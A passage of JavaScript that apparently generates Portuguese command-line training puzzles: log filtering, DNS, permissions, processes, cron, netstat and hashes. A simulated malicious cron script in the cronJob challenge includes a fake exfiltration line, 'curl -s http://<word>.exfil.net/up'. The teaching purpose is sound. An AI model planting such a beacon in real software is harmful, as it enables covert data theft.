        hints: ["Buscar só ERRO perde as linhas Erro e erro.", "Busque ignorando maiúsculas e conte: grep -i -c erro (ou find /i /c \"erro\").", `São ${n} linhas.`],
        ans: `ERROS-${n}`
      };
    },
    diffFiles({ w, rng }) {
      const old = pick(otherWords([w], 1, rng), rng);
      const keys = ["host", "porta", "usuario", "modo", "timeout", "log", "cache", "admin_token", "idioma", "tema", "fuso", "backup", "retencao", "alerta"];
      const base = keys.map((k) => `${k}=${k === "admin_token" ? old : pick(["on", "off", "auto", "8080", "30", "pt-BR", "UTC", "diario"], rng)}`);
      const changed = base.map((l) => (l.startsWith("admin_token=") ? `admin_token=${rot13Str(w)}` : l));
      return {
        name: "O Que Mudou", format: "ALTERADO-PALAVRA", steps: 2, learn: ["diff"],
        desc: "Alguém alterou uma linha de config_atual.txt em relação a config_original.txt. O valor novo foi gravado em ROT13. Qual é ele?",
        files: { "config_original.txt": base.join("\n"), "config_atual.txt": changed.join("\n") },
        env: { AUDITORIA: "ON" },
        hints: ["Comparar 14 linhas no olho é fácil de errar.", "diff config_original.txt config_atual.txt (ou fc no Windows); depois rot13 no valor novo.", `O valor antigo era ${old}.`],
        ans: `ALTERADO-${w}`
      };
    },
    nthLine({ w, rng }) {
      const n = rint(rng, 20, 70);
      const pool = otherWords([w], 59, rng);
      const lines = Array.from({ length: 80 }, (_, k) => `registro: ${k === n - 1 ? w : pool[k % pool.length]}`);
      return {
        name: "Linha Exata", format: "LINHA-PALAVRA", steps: 3, learn: ["head-tail"],
        desc: "livro.txt tem 80 linhas parecidas. A variável LINHA diz qual delas guarda a resposta.",
        files: { "livro.txt": lines.join("\n") },
        env: { LINHA: String(n) },
        hints: ["Primeiro veja o número da linha no ambiente.", "head -n N livro.txt | tail -n 1 mostra só a linha N (grep -n também numera).", `A linha é a ${n}.`],
        ans: `LINHA-${w}`
      };
    },
    timestamp({ w, rng }) {
      const users = otherWords([w], 9, rng);
      const times = new Set();
      while (times.size < 10) times.add(hhmm(rng));
      const sorted = [...times].sort();
      const target = sorted[rint(rng, 2, 8)];
      const acts = ["login", "leitura", "copia", "logout", "upload", "download"];
      let u = 0;
      const lines = sorted.map((h) => `${h} usuario=${h === target ? w : users[u++]} acao=${pick(acts, rng)}`);
      return {
        name: "Horário Suspeito", format: "HORA-PALAVRA", steps: 2, learn: ["filtro-env"],
        desc: "Alguém acessou o sistema no horário suspeito indicado no ambiente. Descubra quem foi em acesso.log.",
        files: { "acesso.log": lines.join("\n") },
        env: { HORA_SUSPEITA: target },
        hints: ["O horário está nas variáveis de ambiente.", `Veja o horário com ${ENV} e busque: ${SEARCH} ${target} acesso.log`, `O usuário é ${w}.`],
        ans: `HORA-${w}`
      };
    },
    cutCsv({ w, rng }) {
      const setores = ["VENDAS", "RH", "TI", "FINANCEIRO", "SUPORTE", "JURIDICO"];
      const ramal = rint(rng, 1000, 9999);
      const names = otherWords([w], 19, rng);
      const rows = names.map((n, k) => `${k + 1},${n},${pick(setores, rng)},${rint(rng, 1000, 9999)}`);
      rows.splice(rint(rng, 3, 17), 0, `0,${w},SEGURANCA,${ramal}`);
      const csv = ["id,nome,setor,ramal", ...rows.map((r, k) => r.replace(/^\d+/, String(k + 1)))];
      return {
        name: "Planilha", format: "RAMAL-NUMERO", steps: 2, learn: ["cut"],
        desc: "funcionarios.csv tem 20 pessoas. Qual é o ramal da única pessoa do setor SEGURANCA?",
        files: { "funcionarios.csv": csv.join("\n") },
        env: { SEPARADOR: "," },
        hints: ["Filtre a linha do setor e pegue só a coluna do ramal.", "grep SEGURANCA funcionarios.csv | cut -d, -f4", `A pessoa é ${w}.`],
        ans: `RAMAL-${ramal}`
      };
    },
    findName({ w, rng }) {
      const dirs = ["projetos/alfa", "projetos/beta", ".config/app", ".config/.antigo/x", "midia/fotos", "midia/.lixeira", "tmp/a/b", "tmp/c"];
      const files = { "leiame.txt": "Um arquivo .chave foi perdido em alguma subpasta (talvez oculta)." };
      dirs.forEach((d) => (files[`${d}/notas.txt`] = pick(NOISE, rng)));
      const spot = pick(dirs.filter((d) => d.includes(".")), rng);
      files[`${spot}/perdido.chave`] = `Chave: ${w}`;
      return {
        name: "Arquivo Perdido", format: "ACHADO-PALAVRA", steps: 2, learn: ["find"],
        desc: "Um arquivo terminado em .chave sumiu em 8 subpastas, algumas ocultas. Procure em todas de uma vez.",
        files,
        env: { EXTENSAO: ".chave" },
        hints: ["Existe busca por nome que desce em todas as subpastas.", "find . -name \"*.chave\" (Linux) ou dir /s /b /a *.chave (Windows). Depois leia pelo caminho.", `Ele está em ${spot}/.`],
        ans: `ACHADO-${w}`
      };
    },
    netDns({ i, t, w, rng }) {
      const alias = `cofre${pad2(rint(rng, 1, 99))}.intranet`, real = `${lower(w)}.intranet`;
      const ip = randIp(rng, t);
      const decoys = otherWords([w], 2, rng).map((d) => ({ ip: randIp(rng, t), names: [`${lower(d)}.intranet`], ttl: 64 }));
      return {
        name: "Endereço do Servidor", format: "DNS-NOME-ULTIMO", steps: 2, learn: ["nslookup"],
        desc: "O servidor do chamado.txt é só um apelido. Descubra o nome verdadeiro dele e o último número do IP.",
        files: { "chamado.txt": `Servidor: ${alias}\nResposta: DNS-<NOME VERDADEIRO, sem .intranet>-<ultimo numero do IP>` },
        env: { DNS: "10.0.0.53" },
        net: { hosts: [{ ip, names: [real], cname: alias, ttl: 64 }, ...decoys] },
        hints: ["Apelidos são resolvidos pelo DNS (nome canônico).", "Leia o apelido em chamado.txt; nslookup <apelido> mostra o nome verdadeiro e o endereço.", `O nome é ${lower(w)}.intranet.`],
        ans: `DNS-${w}-${ip.split(".")[3]}`
      };
    },
    symlink({ w, w2 }) {
      const target = `.cofre/${lower(w)}/backup.tar`;
      return {
        name: "Atalho", format: "LINK-PALAVRA", steps: 1, learn: ["link"],
        desc: "ultimo_backup é um atalho (link). Para qual pasta dentro de .cofre/ ele aponta? Responda LINK-<pasta>.",
        files: {
          ultimo_backup: { link: target },
          backup_antigo: { link: `.cofre/${lower(w2)}/backup.tar` },
          [target]: "(backup recente)",
          [`.cofre/${lower(w2)}/backup.tar`]: "(backup antigo)"
        },
        env: { BACKUP: "ultimo_backup" },
        hints: ["Ler o atalho mostra o conteúdo do destino, não o caminho.", "ls -l (ou dir /q) mostra 'nome -> destino'; readlink ultimo_backup mostra só o destino.", `A pasta começa com ${w[0]}.`],
        ans: `LINK-${w}`
      };
    },
    uniqOnly({ w, rng }) {
      const pairs = otherWords([w], 18, rng);
      const lines = shuffle([...pairs, ...pairs, w], rng);
      return {
        name: "O Sem Par", format: "SOLO-PALAVRA", steps: 2, learn: ["uniq"],
        desc: "chaves.txt tem 37 linhas. Toda chave aparece duas vezes, menos uma. Qual?",
        files: { "chaves.txt": lines.join("\n") },
        env: { REGRA: "PARES" },
        hints: ["Ordenar junta as repetidas; depois é só pedir as que aparecem uma vez.", "sort chaves.txt | uniq -u", `Ela começa com ${w.slice(0, 2)}.`],
        ans: `SOLO-${w}`
      };
    },
    ttlOs({ t, w, rng }) {
      const names = shuffle([w, ...otherWords([w], 3, rng)], rng);
      const ttls = shuffle([64, 64, 255], rng);
      let k = 0;
      const hosts = names.map((n) => ({ ip: randIp(rng, t), names: [`${lower(n)}.lan`], ttl: n === w ? 128 : ttls[k++] }));
      return {
        name: "Qual é Windows?", format: "WIN-NOME", steps: 5, learn: ["ttl"],
        desc: "Dos quatro servidores em servidores.txt, só um roda Windows. O ping entrega o sistema pelo TTL.",
        files: { "servidores.txt": names.map((n) => `${lower(n)}.lan`).join("\n") + "\nResposta: WIN-<NOME, sem .lan>" },
        env: { DICA: "TTL" },
        net: { hosts },
        hints: ["Cada sistema começa o TTL num valor típico.", "Linux responde com TTL 64, Windows com 128, roteadores com 255. Faça ping em cada um.", "Procure TTL=128."],
        ans: `WIN-${w}`
      };
    },
    tarExtract({ w, rng }) {
      const other = pick(otherWords([w], 1, rng), rng);
      return {
        name: "Pacote Fechado", format: "TAR-PALAVRA", steps: 3, learn: ["tar"],
        desc: "backup.tar.gz é um pacote compactado: lê-lo direto mostra lixo. Veja o que tem dentro, extraia e leia a senha.",
        files: {
          "backup.tar.gz": { tar: { "relatorio/leiame.txt": `Rascunho antigo: ${other}`, "relatorio/senha.txt": `Senha: ${w}` } },
          "leiame.txt": "Restaure o backup.tar.gz para recuperar a senha."
        },
        env: { FORMATO: "TAR" },
        hints: ["Um .tar.gz junta e compacta vários arquivos num só.", "tar -tf backup.tar.gz lista; tar -xf backup.tar.gz extrai. Depois entre na pasta criada.", `A senha não é ${other}.`],
        ans: `TAR-${w}`
      };
    },
    traceroute({ t, w, w2, rng }) {
      const target = `${lower(w2)}.com.br`;
      const hops = [
        { name: "gateway.lan", ip: `10.${t}.0.1` },
        { name: "borda.provedor.net", ip: extIp(rng) },
        { name: "sp1.backbone.net", ip: extIp(rng) },
        { name: `${lower(w)}.backbone.net`, ip: extIp(rng) },
        null, null, null
      ];
      return {
        name: "Onde a Rota Cai", format: "ROTA-NOME", steps: 2, learn: ["traceroute"],
        desc: `${target} não abre. Descubra qual foi o ÚLTIMO roteador que respondeu no caminho. Responda ROTA-<primeira parte do nome>.`,
        files: { "chamado.txt": `Site fora do ar: ${target}\nResposta: ROTA-<nome do ultimo roteador que respondeu, so a parte antes do primeiro ponto>` },
        env: { ALVO: target },
        net: { hosts: [{ ip: extIp(rng), names: [target], up: false, route: hops }] },
        hints: ["O ping só diz que não chega; outro comando mostra cada salto do caminho.", `traceroute ${target} (ou tracert). Linhas com * * * não responderam.`, "O último que respondeu é o 4º salto."],
        ans: `ROTA-${w}`
      };
    },

    // ================= DIFÍCIL =================
    duBig({ w, rng }) {
      const names = shuffle([w, ...otherWords([w], 4, rng)], rng);
      const totals = new Set();
      const files = { "alerta.txt": "Disco 98% cheio! Qual pasta esta ocupando mais espaco?\nResposta: DISCO-<nome da pasta sem proj_>" };
      const big = rint(rng, 900, 1400);
      names.forEach((n) => {
        let total = n === w ? big : rint(rng, 200, 850);
        while (totals.has(total)) total++;
        totals.add(total);
        // 4 arquivos por pasta: o tamanho fica espalhado, não dá para achar pelo maior arquivo
        const parts = [Math.floor(total * 0.4), Math.floor(total * 0.3), Math.floor(total * 0.2)];
        parts.push(total - parts[0] - parts[1] - parts[2]);
        parts.forEach((kb, k) => (files[`proj_${lower(n)}/parte${k + 1}.dat`] = { content: "(dados)", size: kb * 1024 }));
      });
      return {
        name: "Disco Cheio", format: "DISCO-NOME", steps: 1, learn: ["du"],
        desc: "O disco está quase cheio. Entre as pastas proj_*, qual ocupa mais espaço no total?",
        files,
        env: { USO_DISCO: "98%" },
        hints: ["O tamanho que importa é a soma de cada pasta, não de um arquivo.", "du -s * mostra o total de cada pasta (du -sh para ler fácil).", `A maior pasta tem ${big} KB.`],
        ans: `DISCO-${w}`
      };
    },
    trSubst({ w, rng }) {
      const abc = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
      const key = shuffle(abc.split(""), rng).join("");
      const enc = w.split("").map((c) => key[abc.indexOf(c)]).join("");
      return {
        name: "Alfabeto Trocado", format: "TR-PALAVRA", steps: 3, learn: ["tr"],
        desc: "msg.txt foi cifrada trocando cada letra do alfabeto por outra. A tabela está em tabela.txt.",
        files: { "tabela.txt": `NORMAL: ${abc}\nCIFRA:  ${key}`, "msg.txt": enc },
        env: { METODO: "SUBSTITUICAO" },
        hints: ["Para desfazer, troque cada letra da linha CIFRA pela letra NORMAL da mesma posição.", "O comando tr faz a troca: tr '<CIFRA>' '<NORMAL>'. Funciona com pipe.", `A primeira letra é ${w[0]}.`],
        ans: `TR-${w}`
      };
    },
    chmodRun({ w, rng }) {
      const k = rint(rng, 5, 60);
      return {
        name: "Sem Permissão", format: "EXEC-PALAVRA", steps: 3, learn: ["chmod"],
        desc: "abrir.sh revela a senha quando é executado, mas não tem permissão de execução.",
        files: {
          "abrir.sh": { content: `#!/bin/sh\n# revela a senha\necho ${xorList(w, k)} | xor ${k}`, mode: "-rw-r--r--" },
          "leiame.txt": "Execute abrir.sh para obter a senha."
        },
        env: { SHELL: "/bin/sh" },
        hints: ["ls -l mostra as permissões: falta o x (executar).", "Dê permissão com chmod +x e rode com ./abrir.sh.", `O script usa XOR com chave ${k}.`],
        ans: `EXEC-${w}`
      };
    },
    fileType({ w, rng }) {
      const files = { "leiame.txt": "Uma destas fotos nao e foto. Ela guarda a senha." };
      const fake = rint(rng, 1, 10);
      for (let k = 1; k <= 10; k++) {
        const name = `img${pad2(k)}.jpg`;
        files[name] = k === fake ? `Isto nao e uma imagem.\nSenha: ${w}` : "ÿØÿà" + junk(rng, 60);
      }
      return {
        name: "Foto Falsa", format: "TIPO-PALAVRA", steps: 2, learn: ["file"],
        desc: "Há 10 arquivos .jpg. Um deles é um texto disfarçado de foto. Ache-o sem abrir um por um.",
        files,
        env: { EXTENSAO: ".jpg" },
        hints: ["A extensão do nome pode mentir; o conteúdo não.", "file * mostra o tipo real de cada arquivo.", `É o img${pad2(fake)}.jpg.`],
        ans: `TIPO-${w}`
      };
    },
    sedClean({ w, rng }) {
      const tok = pick(["QZ", "XK", "WJ", "ZQ", "KX"], rng);
      const phrase = `A SENHA E ${w}`;
      const noisy = phrase.split("").join(tok);
      return {
        name: "Ruído na Linha", format: "SED-PALAVRA", steps: 2, learn: ["sed"],
        desc: "interceptado.txt veio cheio de ruído: um mesmo par de letras foi inserido entre cada caractere. Limpe.",
        files: { "interceptado.txt": noisy },
        env: { RUIDO: tok },
        hints: ["O ruído está no ambiente. Apague todas as ocorrências dele.", "sed 's/<RUIDO>//g' interceptado.txt", `A frase começa com A SENHA E ${w[0]}.`],
        ans: `SED-${w}`
      };
    },
    psKill({ w, w2, rng }) {
      const base = rint(rng, 300, 900);
      const procs = [
        { pid: 1, ppid: 0, user: "root", cpu: 0.0, cmd: "/sbin/init" },
        { pid: base + 12, ppid: 1, user: "root", cpu: 0.1, cmd: "/usr/sbin/sshd" },
        { pid: base + 40, ppid: 1, user: "www", cpu: 1.2, cmd: "nginx: worker" },
        { pid: base + 77, ppid: 1, user: "root", cpu: 0.0, cmd: "/usr/sbin/cron" },
        { pid: base + 150 + rint(rng, 1, 99), ppid: 1, user: "op", cpu: 98.7, cmd: `./${lower(w2)}_miner --threads 8`,
          onKill: { msg: "CPU normalizada. Um arquivo novo apareceu: liberado.txt", files: { "liberado.txt": `Codigo de liberacao: ${w}` } } },
        { pid: base + 301, ppid: 1, user: "op", cpu: 0.3, cmd: "python3 backup.py" },
        { pid: base + 320, ppid: 1, user: "op", cpu: 0.0, cmd: "bash" }
      ];
      return {
        name: "CPU a 99%", format: "CPU-PALAVRA", steps: 3, learn: ["ps-kill"],
        desc: "A máquina está lenta: um processo está usando quase toda a CPU. Encerre-o; o sistema libera o código.",
        files: { "alerta.txt": "Uso de CPU: 99%. Encontre o processo culpado e encerre." },
        env: { CPU: "99%" },
        procs,
        hints: ["Liste os processos e olhe a coluna de CPU.", "ps aux (ou tasklist) mostra o PID; kill <PID> (ou taskkill /PID <PID>) encerra.", `O culpado é ${lower(w2)}_miner.`],
        ans: `CPU-${w}`
      };
    },
    passwdUid0({ w, rng }) {
      const users = otherWords([w], 9, rng).map(lower);
      const lines = ["root:x:0:0:root:/root:/bin/bash", "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin"];
      users.forEach((u, k) => lines.push(`${u}:x:${1001 + k}:${1001 + k}:${u}:/home/${u}:/bin/bash`));
      lines.splice(rint(rng, 3, 9), 0, `${lower(w)}:x:0:${1100 + rint(rng, 0, 50)}:suporte:/home/${lower(w)}:/bin/bash`);
      return {
        name: "Conta Fantasma", format: "FANTASMA-NOME", steps: 1, learn: ["passwd"],
        desc: "passwd lista as contas do sistema. Além do root, alguém tem UID 0 (poder total). Quem?",
        files: { passwd: lines.join("\n") },
        env: { ARQUIVO: "passwd" },
        hints: ["O UID é o 3º campo, separado por dois-pontos.", "cut -d: -f1,3 passwd mostra nome e UID; procure os de UID 0.", `O nome começa com ${lower(w)[0]}.`],
        ans: `FANTASMA-${w}`
      };
    },
    stringsBin({ w, rng }) {
      const blob = junk(rng, 120) + "ÿ" + `SENHA=${b64Str(w)}` + "ÿ" + junk(rng, 140) + "x" + junk(rng, 60);
      return {
        name: "Binário Mudo", format: "STR-PALAVRA", steps: 2, learn: ["strings"],
        desc: "dump.bin é um arquivo binário: ler direto mostra só símbolos. Extraia o texto legível escondido nele (a senha está em Base64).",
        files: { "dump.bin": blob },
        env: { ORIGEM: "memoria" },
        hints: ["Binários guardam textos no meio dos bytes.", "strings dump.bin mostra só os trechos legíveis; depois base64 -d no valor.", "Procure a linha que começa com SENHA=."],
        ans: `STR-${w}`
      };
    },
    netPort({ t, w, rng }) {
      const host = `srv-${lower(pick(WORDS, rng))}.corp`;
      const port = 1024 + Math.floor(rng() * 60000);
      return {
        name: "Porta Secreta", format: "PORTA-NUMERO-PALAVRA", steps: 4, learn: ["nmap-nc"],
        desc: `Um serviço escondido roda numa porta incomum de ${host}. Varra as portas, conecte nela e decodifique o que ela responder.`,
        files: { "alvo.txt": `Servidor: ${host}\nResposta: PORTA-<numero da porta>-<palavra>` },
        env: { ALVO: host },
        net: {
          hosts: [{
            ip: randIp(rng, t), names: [host], ttl: 64,
            ports: {
              22: { svc: "ssh", banner: "SSH-2.0-OpenSSH_9.6" },
              80: { svc: "http", banner: "HTTP/1.1 200 OK" },
              [port]: { svc: "desconhecido", banner: `CMD-ZERO cofre v1\nCHAVE (ROT13): ${rot13Str(w)}` }
            }
          }]
        },
        hints: ["Uma varredura de portas mostra quais serviços estão abertos.", "Varra o servidor, conecte na porta estranha e desfaça o ROT13.", `Porta ${port}.`],
        ans: `PORTA-${port}-${w}`
      };
    },
    md5Find({ w, rng }) {
      const names = shuffle([w, ...otherWords([w], 5, rng)], rng).map(lower);
      const files = {};
      const manifest = [];
      names.forEach((n) => {
        const good = `servidor=${n}\nporta=22\nmodo=seguro\nlog=on`;
        manifest.push(`${md5(good)}  ${n}.conf`);
        files[`${n}.conf`] = n === lower(w) ? good.replace("modo=seguro", "modo=aberto") : good;
      });
      files["manifesto.md5"] = manifest.join("\n");
      return {
        name: "Arquivo Adulterado", format: "HASH-NOME", steps: 2, learn: ["md5"],
        desc: "manifesto.md5 guarda o hash MD5 original de cada .conf. Um deles foi alterado (mesmo tamanho). Qual?",
        files,
        env: { ALGORITMO: "MD5" },
        hints: ["Calcule o hash de cada .conf e compare com o manifesto.", "md5sum *.conf (ou certutil -hashfile <arq> MD5) e compare linha a linha.", "O arquivo alterado tem o mesmo tamanho dos outros: só o hash denuncia."],
        ans: `HASH-${w}`
      };
    },
    awkSum({ rng }) {
      const prods = ["CABO", "MOUSE", "TECLADO", "MONITOR", "HUB", "WEBCAM"];
      const target = pick(prods, rng);
      let sum = 0;
      const lines = Array.from({ length: 30 }, (_, k) => {
        const p = k % 5 === 2 ? target : pick(prods, rng);
        const v = rint(rng, 10, 480);
        if (p === target) sum += v;
        return `2026-11-${pad2(1 + k)} ${p} ${v}`;
      });
      return {
        name: "Fechamento do Mês", format: "TOTAL-NUMERO", steps: 2, learn: ["awk"],
        desc: "vendas.txt tem DATA PRODUTO VALOR. Some todas as vendas do produto indicado no ambiente.",
        files: { "vendas.txt": lines.join("\n") },
        env: { PRODUTO: target },
        hints: ["Somar à mão 30 linhas é pedir para errar.", `awk '$2=="${target}" {s+=$3} END {print s}' vendas.txt`, `Há ${lines.filter((l) => l.includes(` ${target} `)).length} vendas desse produto.`],
        ans: `TOTAL-${sum}`
      };
    },
    netCurl({ t, w, rng }) {
      const host = `www.${lower(pick(WORDS, rng))}.corp`;
      const path = `/area-${rint(rng, 100, 999)}`;
      return {
        name: "Robôs Proibidos", format: "WEB-PALAVRA", steps: 4, learn: ["curl"],
        desc: `O site http://${host} parece vazio. Sites contam aos buscadores o que esconder. Ache a área secreta e decodifique o token.`,
        files: { "chamado.txt": `Site: http://${host}/` },
        env: { SITE: `http://${host}/` },
        net: {
          hosts: [{
            ip: randIp(rng, t), names: [host], ttl: 64,
            ports: { 80: { svc: "http", banner: "HTTP/1.1 200 OK" } },
            http: {
              "/": "<html><h1>Em construcao</h1></html>",
              "/robots.txt": `User-agent: *\nDisallow: ${path}`,
              [path]: `<html>Area restrita. token=${b64Str(w)}</html>`
            }
          }]
        },
        hints: ["Existe um arquivo padrão que diz aos buscadores quais caminhos não visitar.", "Baixe /robots.txt com curl, siga o Disallow e decodifique o token (Base64).", `O caminho é ${path}.`],
        ans: `WEB-${w}`
      };
    },
    caesarBrute({ w, rng }) {
      const k = pick([3, 5, 7, 9, 11, 15, 17, 19, 21, 23], rng);
      return {
        name: "César sem Chave", format: "BRUTA-PALAVRA", steps: 1, learn: ["caesar"],
        desc: "interceptado.txt foi cifrado com César, mas ninguém sabe o deslocamento. São só 25 possibilidades.",
        files: { "interceptado.txt": `Cifrado: ${caesarStr(`A SENHA E ${w}`, k)}` },
        env: { CHAVE: "DESCONHECIDA" },
        hints: ["Sem a chave, teste todas e veja qual vira português.", "caesar -a <texto ou arquivo> mostra os 25 deslocamentos.", `O deslocamento é ${k}.`],
        ans: `BRUTA-${w}`
      };
    },
    netstatRev({ t, w, rng }) {
      const myIp = `10.${t}.${rint(rng, 1, 200)}.${rint(rng, 2, 250)}`;
      const bad = extIp(rng);
      const conns = [
        { proto: "tcp", local: `0.0.0.0:22`, remote: "0.0.0.0:*", state: "LISTEN" },
        { proto: "tcp", local: `0.0.0.0:80`, remote: "0.0.0.0:*", state: "LISTEN" },
        { proto: "tcp", local: `${myIp}:22`, remote: `10.${t}.0.5:51122`, state: "ESTABLISHED" },
        { proto: "tcp", local: `${myIp}:${rint(rng, 40000, 60000)}`, remote: `${bad}:4444`, state: "ESTABLISHED" },
        { proto: "tcp", local: `${myIp}:${rint(rng, 40000, 60000)}`, remote: `10.${t}.0.53:53`, state: "TIME_WAIT" },
        { proto: "tcp", local: `${myIp}:80`, remote: `10.${t}.3.17:60412`, state: "ESTABLISHED" }
      ];
      return {
        name: "Conexão Suspeita", format: "EXFIL-NOME", steps: 2, learn: ["netstat"],
        desc: "Dados estão vazando desta máquina para fora da rede interna (10.x). Ache a conexão e descubra o nome do destino.",
        files: { "alerta.txt": "Trafego anormal saindo para a internet.\nResposta: EXFIL-<primeira parte do nome do destino>" },
        env: { REDE_INTERNA: "10.0.0.0/8" },
        net: { local: { ip: myIp }, conns, hosts: [{ ip: bad, names: [`${lower(w)}.exfil.net`], ttl: 52 }] },
        hints: ["Liste as conexões ativas; a que sai da rede 10.x é a suspeita.", "netstat -an mostra as conexões; nslookup <IP> faz o DNS reverso.", `O IP de destino é ${bad}.`],
        ans: `EXFIL-${w}`
      };
    },
    logTop({ t, rng }) {
      const ips = Array.from({ length: 5 }, () => randIp(rng, t));
      const counts = [9 + Math.floor(rng() * 4), 6, 5, 4, 3];
      const users = ["root", "admin", "operador", "backup", "suporte"];
      const lines = [];
      ips.forEach((ip, k) => { for (let c = 0; c < counts[k]; c++) lines.push(`FALHA login ${pick(users, rng)} de ${ip}`); });
      for (let c = 0; c < 12; c++) lines.push(`OK login ${pick(users, rng)} de ${randIp(rng, t)}`);
      const stamped = shuffle(lines, rng).map((l, k) => `2026-11-30 03:${pad2(10 + Math.floor(k / 2))}:${pad2((k * 7) % 60)} ${l}`);
      return {
        name: "Força Bruta", format: "ATAQUE-IP (com - no lugar dos pontos)", steps: 6, learn: ["contagem"],
        desc: "auth.log registra tentativas de login. Descubra o IP que mais falhou (o atacante).",
        files: { "auth.log": stamped.join("\n") },
        env: { DICA: "PIPES" },
        hints: ["Filtre as falhas, isole o IP de cada linha e conte quantas vezes cada um aparece.", "Encadeie com |: grep, cut (o IP é o campo 7, separado por espaço), sort e uniq -c.", `O atacante falhou ${counts[0]} vezes.`],
        ans: `ATAQUE-${ips[0].replace(/\./g, "-")}`
      };
    },

    // ================= MAGO =================
    xorKnown({ w, rng }) {
      const k = rint(rng, 20, 120);
      return {
        name: "XOR sem Chave", format: "XOR-PALAVRA", steps: 3, learn: ["xor"],
        desc: "bytes.txt foi embaralhado com XOR e a chave sumiu. Mas toda mensagem do SOMBRA começa com CMD.",
        files: { "bytes.txt": xorList(`CMD-${w}`, k), "nota.txt": "Toda mensagem do SOMBRA comeca com CMD.\nTabela ASCII: C=67 M=77 D=68" },
        env: { CHAVE_XOR: "PERDIDA" },
        hints: ["XOR é reversível: cifrado ^ original = chave.", "Faça calc <primeiro número> ^ 67 para achar a chave; depois xor <chave> bytes.txt.", `A chave é ${k}.`],
        ans: `XOR-${w}`
      };
    },
    triple({ w }) {
      return {
        name: "Tripla Camada", format: "TRIPLA-PALAVRA", steps: 4, learn: ["pipe-cadeia"],
        desc: "nexo.dat passou por três transformações, listadas no ambiente na ordem em que foram aplicadas. Desfaça todas.",
        files: { "nexo.dat": b64Str(rot13Str(revStr(w))) },
        env: { ETAPA_1: "REV", ETAPA_2: "ROT13", ETAPA_3: "BASE64" },
        hints: ["Desfaça da última transformação para a primeira.", "Dá para encadear as três ferramentas com | numa linha só.", `A palavra é ${w}.`],
        ans: `TRIPLA-${w}`
      };
    },
    regexCode({ rng }) {
      const L = () => String.fromCharCode(65 + rint(rng, 0, 25));
      const D = () => String(rint(rng, 0, 9));
      const rep = (f, n) => Array.from({ length: n }, f).join("");
      const ok = `${rep(L, 3)}-${rep(D, 4)}-${rep(L, 2)}`;
      const re = /^[A-Z]{3}-[0-9]{4}-[A-Z]{2}$/;
      const breakers = [
        () => `${rep(L, 3)}-${rep(D, 3)}-${rep(L, 2)}`,
        () => `${rep(L, 3)}-${rep(D, 5)}-${rep(L, 2)}`,
        () => `${rep(L, 4)}-${rep(D, 4)}-${rep(L, 2)}`,
        () => `${rep(L, 3)}${rep(D, 4)}-${rep(L, 2)}`,
        () => `${rep(L, 3)}-${rep(D, 4)}-${rep(L, 3)}`,
        () => `${rep(L, 3).toLowerCase()}-${rep(D, 4)}-${rep(L, 2)}`,
        () => `${rep(L, 3)}-${rep(D, 2)}${L()}${D()}-${rep(L, 2)}`,
        () => `${rep(L, 3)}-${rep(D, 4)}-${L()}${D()}`
      ];
      const lines = [];
      while (lines.length < 40) {
        const c = pick(breakers, rng)();
        if (!re.test(c)) lines.push(c);
      }
      lines.splice(rint(rng, 5, 35), 0, ok);
      return {
        name: "Formato Exato", format: "REGEX-CODIGO", steps: 1, learn: ["regex"],
        desc: "codigos.txt tem 41 códigos quase iguais. Só um segue o formato: 3 letras MAIÚSCULAS, hífen, 4 dígitos, hífen, 2 letras MAIÚSCULAS.",
        files: { "codigos.txt": lines.join("\n") },
        env: { FORMATO: "AAA-0000-AA" },
        hints: ["Escreva o formato como uma expressão regular e filtre.", "grep -E '^[A-Z]{3}-[0-9]{4}-[A-Z]{2}$' — sem -i! No findstr /r repita as classes: [A-Z][A-Z][A-Z]-...", `O código válido começa com ${ok.slice(0, 3)}.`],
        ans: `REGEX-${ok}`
      };
    },
    cronJob({ w, w2, rng }) {
      const script = `.cache/.sync/atualiza.sh`;
      const m = rint(rng, 1, 59), h = rint(rng, 2, 4);
      return {
        name: "Tarefa Agendada", format: "CRON-PALAVRA", steps: 3, learn: ["cron"],
        desc: "Toda madrugada algo roda sozinho nesta máquina. Ache a tarefa agendada estranha e o que ela carrega.",
        files: {
          "alerta.txt": "Picos de rede de madrugada. Verifique as tarefas agendadas.",
          "scripts/backup.sh": "#!/bin/sh\ntar -cf /backup/home.tar /home",
          "scripts/limpa.sh": "#!/bin/sh\nrm -rf /tmp/*",
          [script]: { content: `#!/bin/sh\n# chave (hex): ${hexStr(w)}\ncurl -s http://${lower(w2)}.exfil.net/up`, mode: "-rwxr-xr-x" }
        },
        env: { USER: "op" },
        cron: [
          "# m h  dom mon dow  comando",
          "0 1 * * *    ~/scripts/backup.sh",
          "30 6 * * 1   ~/scripts/limpa.sh",
          `${m} ${h} * * *   ~/${script}`
        ].join("\n"),
        hints: ["As tarefas agendadas ficam no crontab, não num arquivo da pasta.", "crontab -l lista; leia o script estranho e converta a chave hexadecimal.", `O script fica em ~/${script}.`],
        ans: `CRON-${w}`
      };
    },
    whichPath({ w, rng }) {
      const decoy = pick(otherWords([w], 1, rng), rng);
      return {
        name: "Comando Sequestrado", format: "PATH-PALAVRA", steps: 3, learn: ["path"],
        desc: "Existem três programas chamados relatorio. O sistema roda o primeiro que acha no PATH. Qual roda de verdade?",
        files: {
          "bin/relatorio": { content: `#!/bin/sh\n# oficial\n# assinatura (rot13): ${rot13Str(decoy)}`, mode: "-rwxr-xr-x" },
          ".local/bin/relatorio": { content: `#!/bin/sh\n# assinatura (rot13): ${rot13Str(w)}`, mode: "-rwxr-xr-x" },
          "ferramentas/relatorio": { content: "#!/bin/sh\n# versao de teste (desativada)", mode: "-rw-r--r--" },
          "leiame.txt": "O comando relatorio esta dando resultados estranhos."
        },
        env: { HOME: "/home/op", PATH: "/home/op/.local/bin:/home/op/bin:/usr/bin:/bin" },
        hints: ["O PATH é lido da esquerda para a direita.", "which relatorio (ou where) mostra qual arquivo roda; leia-o e desfaça o ROT13.", "Não é o da pasta bin/."],
        ans: `PATH-${w}`
      };
    },
    psParent({ w, w2, rng }) {
      const p = rint(rng, 1200, 1900), c = p + rint(rng, 3, 40);
      const procs = [
        { pid: 1, ppid: 0, user: "root", cpu: 0.0, cmd: "/sbin/init" },
        { pid: p - 230, ppid: 1, user: "root", cpu: 0.1, cmd: "/usr/sbin/sshd" },
        { pid: p, ppid: 1, user: "op", cpu: 0.2, cmd: `/tmp/.${lower(w2)}/vigia`,
          onKill: { msg: "vigia encerrado; o espiao parou de renascer. Um arquivo apareceu: .relatorio_sombra", files: { ".relatorio_sombra": `Chave: ${b64Str(w)} (base64)` }, children: true } },
